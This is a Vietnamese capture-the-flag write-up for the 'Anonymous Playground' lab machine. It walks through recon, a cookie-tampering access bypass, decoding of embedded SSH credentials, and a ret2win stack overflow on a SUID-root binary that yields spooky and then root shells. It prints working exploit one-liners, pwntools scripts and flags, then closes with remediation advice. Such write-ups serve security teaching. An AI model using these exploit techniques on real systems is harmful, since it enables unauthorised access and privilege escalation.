# Write-up: Anonymous Playground

> Chuỗi tấn công: **Recon → Broken Access Control (web) → Giải mã credential → Initial Foothold (SSH) → Horizontal Privesc (ret2win trên binary SUID) → Vertical Privesc (root).**

| Hạng mục | Giá trị |
|---|---|
| Mục tiêu (target) | `10.48.134.16` |
| Dịch vụ mở | 22/tcp (SSH), 80/tcp (HTTP) |
| OS | Ubuntu Linux |
| Flag 1 (user `magna`) | `9184177ecaa83073cbbf36f1414cc029` |
| Flag 2 (user `spooky`) | `69ee352fb139c9d0699f6f399b63d9d7` |
| Flag 3 (root) | `bc55a426e98deb673beabda50f24ce66` |

---

## 1. Trinh sát (Reconnaissance)

### 1.1 Quét cổng & nhận diện dịch vụ (service enumeration)

```bash
nmap -sV -sC 10.48.134.16
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Proving Grounds
| http-robots.txt: 1 disallowed entry
|_/zYdHuAKjP
```

**Giải thích cờ nmap:**
- `-sV`: *version detection* — xác định phần mềm và phiên bản sau mỗi cổng để tra cứu lỗ hổng đã biết (CVE).
- `-sC`: chạy bộ script mặc định (*NSE default scripts*), trong đó `http-robots.txt` tự động đọc file `robots.txt`.

**Bề mặt tấn công (attack surface):** chỉ có SSH và HTTP. SSH thường không phải điểm vào ban đầu (cần credential), nên trọng tâm là **web**. NSE đã lộ ngay một manh mối: entry bị `Disallow` trong `robots.txt` là đường dẫn `/zYdHuAKjP`.

### 1.2 Liệt kê thư mục web (content discovery)

```bash
gobuster dir -u http://10.48.134.16 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -t 50 -x php,html
```

```
images      (Status: 301) [--> /images/]
index.php   (Status: 200)
css         (Status: 301) [--> /css/]
js          (Status: 301) [--> /js/]
fonts       (Status: 301) [--> /fonts/]
```

Ứng dụng là PHP tĩnh, không có panel quản trị lộ ra. Manh mối giá trị nhất vẫn là `/zYdHuAKjP` từ `robots.txt`.

### 1.3 Vì sao `robots.txt` lại là một manh mối

`robots.txt` dùng để *hướng dẫn crawler* (bot của công cụ tìm kiếm) nên tránh index đường dẫn nào. Nó **không phải cơ chế kiểm soát truy cập** — bất kỳ ai cũng đọc được, và chính các đường dẫn bị `Disallow` thường là nơi quản trị viên "giấu" tài nguyên nhạy cảm (security through obscurity).

```
User-agent: *
Disallow: /zYdHuAKjP
```

→ Truy cập trực tiếp `/zYdHuAKjP`.

---

## 2. Truy cập ban đầu qua web — Broken Access Control

### 2.1 Thao túng cookie (client-side authorization bypass)

Khi mở `/zYdHuAKjP`, ứng dụng kiểm tra quyền truy cập **dựa trên một cookie phía client** (ví dụ `access=denied`). Đây là lỗi **Broken Access Control**: quyết định phân quyền được giao cho dữ liệu mà người dùng kiểm soát hoàn toàn, nên có thể giả mạo.

**Khai thác:** mở DevTools / proxy (Burp), sửa cookie từ `denied` → `granted`, reload trang.

```
access = denied   →   access = granted
```

Kết quả trả về:

```
Access granted.
Well done getting this far. But can you go further?

hEzAdCfHzA::hEzAdCfHzAhAiJzAeIaDjBcBhHgAzAfHfN
```

### 2.2 Giải mã credential (substitution cipher)

Chuỗi `user::password` được mã hóa bằng một phép **thay thế ký tự** (mỗi cặp 2 chữ cái ↔ 1 ký tự gốc). Sau khi giải mã:

```
hEzAdCfHzA                          → magna
hEzAdCfHzAhAiJzAeIaDjBcBhHgAzAfHfN  → magnaisanelephant
```

→ Credential: **`magna : magnaisanelephant`**

Việc `hEzAdCfHzA` lặp lại ở đầu cả hai vế xác nhận đây là username (`magna`) đứng trước, khớp với danh sách user thu thập được ở bước liệt kê.

---

## 3. Initial Foothold — SSH với `magna` (Flag 1)

```bash
ssh magna@10.48.134.16    # mật khẩu: magnaisanelephant
```

```bash
magna@ip-10-48-134-16:~$ ls
flag.txt  hacktheworld  note_from_spooky.txt

magna@ip-10-48-134-16:~$ cat flag.txt
9184177ecaa83073cbbf36f1414cc029      # ✅ Flag 1 (user)
```

**Local enumeration** — có hai artefact đáng chú ý trong home:

```bash
magna@ip-10-48-134-16:~$ ls -la
-r-------- 1 magna  magna    33 flag.txt
-rwsr-xr-x 1 root   root   8528 hacktheworld          # ← binary SUID-root
-rw-r--r-- 1 spooky spooky  324 note_from_spooky.txt  # ← gợi ý từ user spooky
```

- `note_from_spooky.txt` đọc tự do → gợi ý cần **reverse engineering** chương trình `hacktheworld`.
- `hacktheworld` có bit **SUID** (`rws`) và chủ sở hữu là **root** → khi chạy, tiến trình mang đặc quyền của root. Đây là vector leo quyền.

---

## 4. Horizontal Privesc: `magna` → `spooky` (Flag 2)

### 4.1 Nhận diện file & chuỗi (file / strings)

```bash
magna@ip-10-48-134-16:~$ file ./hacktheworld
./hacktheworld: setuid ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
  dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2,
  BuildID[sha1]=7de2fcf9c977c96655ebae5f01a013f3294b6b31, not stripped
```

Đọc ra ngay ba yếu tố quyết định:
- `setuid ELF ... 64-bit` — file có bit SUID, kiến trúc x86-64.
- `dynamically linked` — gọi hàm libc (`system`, `setuid`…) qua PLT, địa chỉ hàm import nằm trong bảng `.plt`.
- `not stripped` — **còn bảng symbol** → `radare2` sẽ hiển thị tên hàm thật (`main`, `call_bash`), không phải địa chỉ vô danh. Đây là lý do việc RE rất nhanh.

```bash
magna@ip-10-48-134-16:~$ strings ./hacktheworld
...
setuid
gets            # ← hàm đọc input nguy hiểm
system          # ← thực thi lệnh shell
...
We are Anonymous.
We are Legion.
...
/bin/sh         # ← chuỗi được truyền cho system()
Who do you want to hack?
...
call_bash       # ← tên một hàm trong binary
```

`strings` đã phác ra giả thuyết trước cả khi disassemble: có `gets` (lỗ hổng tràn), có `system("/bin/sh")`, và tồn tại một hàm tên `call_bash` — nhiều khả năng là hàm mục tiêu cần nhảy tới.

### 4.2 Phân tích luồng bằng radare2

```bash
magna@ip-10-48-134-16:~$ r2 -A ./hacktheworld
[x] Analyze all flags starting with sym. and entry0 (aa)
...
[0x00400570]> afl
0x00400570    1 42           entry0
0x00400657    1 129          sym.call_bash      ; ← hàm "ẩn"
0x004006d8    1 56           main
0x00400510    1 6            sym.imp.puts
0x00400560    1 6            sym.imp.sleep
0x00400550    1 6            sym.imp.setuid
0x00400520    1 6            sym.imp.system
0x00400530    1 6            sym.imp.printf
0x00400540    1 6            sym.imp.gets
...
```

`afl` (*analyze function list*) cho thấy danh sách hàm. Hai hàm người viết (user-defined) là `main` (0x004006d8) và `sym.call_bash` (0x00400657). Các `sym.imp.*` là import libc. Lưu ý **`call_bash` có mặt nhưng chưa biết ai gọi nó** — ta sẽ xác minh ở dưới.

#### 4.2.1 Mổ `main` — nguồn gốc lỗ hổng

```asm
[0x00400570]> pdf @ main
┌ 56: int main (int argc, char **argv);
│           ; var char *s @ rbp-0x40          ; ← buffer "s" cách rbp 0x40 (64) byte
│   0x004006d8      push rbp
│   0x004006d9      mov  rbp, rsp
│   0x004006dc      sub  rsp, 0x50            ; cấp 0x50 byte cho stack frame
│   0x004006e7      lea  rdi, str.Who_do_you_want_to_hack ; "Who do you want to hack? "
│   0x004006f3      call sym.imp.printf
│   0x004006f8      lea  rax, [s]            ; rax = &s  (địa chỉ buffer)
│   0x004006fc      mov  rdi, rax            ; đối số 1 của gets = &s
│   0x00400704      call sym.imp.gets        ; ⚠ gets(s) — KHÔNG giới hạn độ dài
│   0x0040070e      leave                    ; khôi phục rsp/rbp
└   0x0040070f      ret                      ; ← return address bị overflow ghi đè tại đây
```

Các yếu tố cần nắm (đọc trực tiếp từ output r2):
- Dòng chú thích `; var char *s @ rbp-0x40` → buffer nằm ở **rbp − 0x40** ⇒ từ đầu buffer tới saved-RBP là **0x40 = 64 byte**. Đây là con số dùng để tính offset ở mục 4.4.
- `call sym.imp.gets` với đối số là `&s`: `gets()` ghi dữ liệu vào buffer **không kiểm tra biên** → **stack buffer overflow**.
- `leave; ret`: `ret` lấy giá trị tại `[rbp+8]` làm địa chỉ trả về. Nếu ta ghi tràn tới đó, ta điều khiển được luồng thực thi.

#### 4.2.2 Mổ `call_bash` — hàm mục tiêu (win function)

```asm
[0x00400657]> pdf @ sym.call_bash
┌ 129: sym.call_bash ();
│   0x00400657      push rbp
│   0x00400658      mov  rbp, rsp
│   0x0040065b      lea  rdi, str.We_are_Anonymous. ; puts("We are Anonymous.")
│   0x00400662      call sym.imp.puts
│   0x0040066c      call sym.imp.sleep              ; sleep(1)
│   ... (lặp lại các câu banner "We are Legion / forgive / forget") ...
│   0x004006b3      lea  rdi, str.Message_corrupted ; "[Message corrupted]...Well...done."
│   0x004006ba      call sym.imp.puts
│   0x004006bf      mov  edi, 0x539                 ; 0x539 = 1337
│   0x004006c4      call sym.imp.setuid             ; ①  setuid(1337)
│   0x004006c9      lea  rdi, str.bin_sh            ; ②  rdi = "/bin/sh"
│   0x004006d0      call sym.imp.system             ; ③  system("/bin/sh")
│   0x004006d5      nop
│   0x004006d6      pop  rbp
└   0x004006d7      ret
```

Đây là trái tim của cả bài. Ba mốc địa chỉ cần ghi nhớ:
- **①** `0x004006c4 call setuid` với `edi = 0x539 (1337)` → hạ `euid` xuống **1337**.
- **②** `0x004006c9 lea rdi, "/bin/sh"` → điểm *ngay sau* khi `setuid` đã trả về.
- **③** `0x004006d0 call system` → mở shell với `/bin/sh`.

Điểm mấu chốt: **địa chỉ ta nhảy vào quyết định shell có quyền gì.** Nhảy vào đầu hàm (`0x00400657`) → đi qua ① → shell = spooky (mục 4). Nhảy vào ② (`0x004006c9`) → bỏ qua ① → shell giữ nguyên root (mục 5).

#### 4.2.3 Xác nhận `call_bash` không được gọi trong luồng bình thường

`main` chỉ gọi `printf` rồi `gets` rồi `ret` — **không hề có `call sym.call_bash`**. Nghĩa là `call_bash` là mã "chết" (dead code) theo luồng hợp lệ, chỉ có thể tới được bằng cách **ghi đè return address**. Đây đúng là mẫu hình **ret2win** (return-to-win-function).

### 4.3 Hai điểm mấu chốt của lỗ hổng

**(a) Lỗ hổng tràn bộ đệm (stack buffer overflow):**
`main` dùng `gets(s)` — hàm đọc input *không giới hạn độ dài* vào buffer 64 byte. Attacker có thể ghi đè **saved RBP** và **return address** trên stack → chiếm quyền điều khiển luồng thực thi.

**(b) "Win function" không bao giờ được gọi trong luồng bình thường:**
`call_bash` tồn tại nhưng `main` không hề tham chiếu đến nó. Đây là bài toán **ret2win** kinh điển: ghi đè return address để *nhảy thẳng* vào `call_bash`.

**(c) Vì sao `setuid(1337)` lại cho shell của `spooky`:**

```bash
magna@ip-10-48-134-16:~$ getent passwd 1337
spooky:x:1337:1002:Spooky,,,:/home/spooky:/bin/bash
```

Binary là **SUID-root** → tiến trình chạy với `euid=0`. Vì đang là root nên `setuid(1337)` **thành công** (root được phép hạ xuống bất kỳ uid nào), và `1337` chính là `spooky`. Kết quả: `system("/bin/sh")` chạy dưới danh nghĩa **spooky**.

### 4.4 Điều kiện khai thác — kiểm tra mitigation với `iI`

```bash
[0x00400570]> iI
arch     x86
bits     64
canary   false     # ❌ KHÔNG có stack canary → ghi đè stack không bị phát hiện
nx       true      #    DEP bật — không chạy được shellcode trên stack
pic      false     # ❌ no-PIE → baddr cố định 0x400000, địa chỉ hàm là hằng số
relro    partial
class    ELF64
...
```

Diễn giải từng dòng quan trọng:
- `canary false`: không có "con hoàng yến" bảo vệ stack → có thể ghi đè saved-RBP và return address mà hàm không abort. **Điều kiện tiên quyết để overflow thành công.**
- `pic false` (no-PIE): ảnh nhị phân nạp ở địa chỉ nền cố định `0x400000`, nên `call_bash = 0x00400657` là **hằng số**, không cần leak địa chỉ. Dùng thẳng vào payload.
- `nx true`: stack không thực thi được — nhưng **vô hại với ta**, vì đây là tấn công *ret2func* (nhảy vào mã có sẵn trong binary), không inject shellcode lên stack.

⇒ Tổ hợp *canary off + no-PIE* biến đây thành một ret2win "sách giáo khoa": chỉ cần padding + 1 địa chỉ cố định.

### 4.5 Tính offset tới return address

Dựa vào chú thích `; var char *s @ rbp-0x40` lấy từ `pdf @ main` ở trên, dựng layout stack frame (địa chỉ cao nằm dưới):

```
rbp-0x40  ┌──────────────────┐
          │  buffer s        │  0x40 = 64 byte   ← gets() bắt đầu ghi từ đây
          │  (64 byte)       │
rbp       ├──────────────────┤
          │  saved RBP       │   8 byte          ← ghi đè tiếp
rbp+0x08  ├──────────────────┤
          │  return address  │   8 byte          ← MỤC TIÊU: ret sẽ nhảy vào đây
          └──────────────────┘
```

→ Số byte "rác" cần ghi để chạm return address:

```
offset = 0x40 (buffer) + 0x08 (saved RBP) = 72 byte
```

Sau 72 byte padding là 8 byte địa chỉ đích. Vì x86-64 là **little-endian**, địa chỉ `0x00400657` được ghi đảo byte:

```
0x00400657  →  \x57\x06\x40\x00\x00\x00\x00\x00
```

> Trong môi trường thật nên xác minh offset bằng cyclic pattern thay vì tin lý thuyết:
> `pattern = cyclic(200)` → gửi vào, xem giá trị trong `rip`/`rsp` khi crash → `cyclic_l(0x...)` trả về đúng 72.

### 4.6 Payload khai thác

```bash
# (...; cat) giữ stdin mở — nếu không, shell nhận EOF và thoát ngay
(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*72 + b"\x57\x06\x40\x00\x00\x00\x00\x00")'; cat) | ./hacktheworld
```

Tương đương với pwntools:

```python
from pwn import *
p = process('./hacktheworld')
p.sendline(b'A'*72 + p64(0x00400657))
p.interactive()
```

**Kiểm chứng:** khi payload trúng, luồng thực thi `ret` từ `main` → nhảy vào `0x00400657` → chạy toàn bộ `call_bash` (in banner) → `setuid(1337)` → `system("/bin/sh")`.

### 4.7 Lấy Flag 2

```bash
magna@ip-10-48-134-16:~$ (python3 -c 'import sys; sys.stdout.buffer.write(b"A"*72 + b"\x57\x06\x40\x00\x00\x00\x00\x00")'; cat) | ./hacktheworld

We are Anonymous.
We are Legion.
We do not forgive.
We do not forget.
[Message corrupted]...Well...done.
id
uid=1004(magna) gid=1004(magna) euid=1337(spooky) groups=1004(magna)
cat /home/spooky/flag.txt
69ee352fb139c9d0699f6f399b63d9d7      # ✅ Flag 2 (spooky)
```

Xác nhận `euid=1337(spooky)` — đúng với phân tích ở 4.3(c): tiến trình SUID-root đã tự hạ quyền xuống spooky qua `setuid(1337)`. Flag nằm trong `/home/spooky/` (chỉ spooky đọc được), đúng như gợi ý từ `note_from_spooky.txt`.

> **Lưu ý về MOVAPS / stack 16-byte alignment:** nếu shell crash (`SIGSEGV` trong `do_system` của glibc do stack không canh 16-byte), nhảy vào `call_bash + 1` (bỏ `push rbp`, lệch thêm 8 byte) bằng `0x00400658`, hoặc chèn một `ret` gadget trước địa chỉ đích để căn lại: `padding + p64(ret_gadget) + p64(0x00400657)`. Tìm gadget: `ropper -f ./hacktheworld --search "ret"` hoặc `objdump -d ./hacktheworld | grep -B1 ret`.

---

## 5. Vertical Privesc: → `root` (Flag 3)

### 5.1 Vì sao vẫn có thể lên root

Mắt xích này dựa hoàn toàn vào đoạn disassembly `call_bash` đã mổ ở **mục 4.2.2**. Chép lại ba lệnh then chốt kèm địa chỉ chính xác từ r2:

```asm
0x004006bf   mov  edi, 0x539          ; chuẩn bị đối số = 1337
0x004006c4   call sym.imp.setuid      ; ①  setuid(1337)      ← HẠ euid 0 → 1337
0x004006c9   lea  rdi, str.bin_sh     ; ②  rdi = "/bin/sh"   ← điểm NGAY SAU ①
0x004006d0   call sym.imp.system      ; ③  system("/bin/sh")
```

Logic quyết định quyền của shell:

1. Binary là **SUID-root**, nên khi kernel nạp tiến trình, `euid = 0 (root)` **ngay từ đầu**, trước khi bất kỳ lệnh nào trong `call_bash` chạy.
2. Lệnh **①** `setuid(1337)` là thứ **tự nguyện vứt bỏ** quyền root, hạ xuống spooky. Đây chính là lý do mục 4 chỉ cho ta shell spooky.
3. Nếu điểm return address của ta trỏ vào **②** `0x004006c9` — tức **ngay sau khi ① đã bị bỏ qua** — thì `setuid(1337)` không bao giờ chạy. Khi `system("/bin/sh")` ở **③** được gọi, `euid` **vẫn là 0** → **shell root**.

> Cùng một primitive ret2win, cùng offset 72 byte. Khác biệt duy nhất là **điểm đáp của return address**:
> - `0x00400657` (đầu `call_bash`) → đi qua `setuid(1337)` → shell **spooky**.
> - `0x004006c9` (giữa `call_bash`, sau `setuid`) → bỏ qua `setuid` → shell **root**.
>
> Đây là bài học cốt lõi: **địa chỉ nhảy quyết định đặc quyền thu được.**

### 5.2 Dựng payload

Offset giữ nguyên **72 byte** (cùng buffer `s @ rbp-0x40` của `main`). Chỉ thay 8 byte địa chỉ đích:

```
0x004006c9  →  (little-endian)  \xc9\x06\x40\x00\x00\x00\x00\x00
```

```bash
# địa chỉ đích 0x004006c9 (sau setuid, trước system) — giữ stdin mở bằng cat
(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*72 + b"\xc9\x06\x40\x00\x00\x00\x00\x00")'; cat) | ./hacktheworld
```

Tương đương pwntools:

```python
from pwn import *
p = process('./hacktheworld')
p.sendline(b'A'*72 + p64(0x004006c9))   # 0x004006c9 = ngay sau call setuid
p.interactive()
```

### 5.3 Kiểm chứng & lấy Flag 3

```bash
magna@ip-10-48-134-16:~$ (python3 -c 'import sys; sys.stdout.buffer.write(b"A"*72 + b"\xc9\x06\x40\x00\x00\x00\x00\x00")'; cat) | ./hacktheworld
id
uid=0(root) gid=1004(magna) groups=1004(magna)
cat /root/flag.txt
bc55a426e98deb673beabda50f24ce66      # ✅ Flag 3 (root)
```

Vì nhảy thẳng vào `0x004006c9`, banner "We are Anonymous…" không in ra (ta đã vượt qua đoạn `puts`) — và quan trọng hơn, `id` trả về `uid=0(root)`, xác nhận `setuid(1337)` đã bị bỏ qua thành công. Hoàn tất chiếm quyền root.

---

## 6. Tổng kết chuỗi tấn công (kill chain)

| Giai đoạn | Kỹ thuật | Lỗ hổng gốc |
|---|---|---|
| 1. Recon | nmap, gobuster, robots.txt | Information disclosure qua `robots.txt` |
| 2. Initial Access | Sửa cookie `denied`→`granted` | **Broken Access Control** (phân quyền phía client) |
| 3. Credential | Giải mã substitution cipher | Credential nhúng, mã hóa yếu |
| 4. Foothold | SSH `magna` | Reuse credential |
| 5. Horizontal | ret2win → `setuid(1337)` | **Stack overflow** (`gets`), binary SUID, không canary/PIE |
| 6. Vertical | ret2win bỏ qua `setuid` → root | SUID-root chạy `system()` với input không kiểm soát |

## 7. Khuyến nghị phòng thủ (remediation)

- **Phân quyền server-side:** không bao giờ dựa vào cookie/tham số client để quyết định truy cập; dùng session có xác thực và kiểm tra ở backend.
- **Không nhúng credential** trong phản hồi; không mã hóa bằng cipher tự chế — dùng hashing chuẩn (bcrypt/argon2) và cơ chế xác thực thật.
- **Loại bỏ `gets()`** — thay bằng `fgets()` có giới hạn độ dài. Bật đầy đủ mitigation khi biên dịch: stack canary (`-fstack-protector-strong`), PIE (`-fPIE -pie`), `FORTIFY_SOURCE`.
- **Tối thiểu hóa SUID:** không đặt bit SUID-root cho binary gọi `system()`/shell. Rà soát định kỳ: `find / -perm -4000 -type f 2>/dev/null`.
- **`robots.txt`** không phải lớp bảo mật — không liệt kê đường dẫn nhạy cảm trong đó.
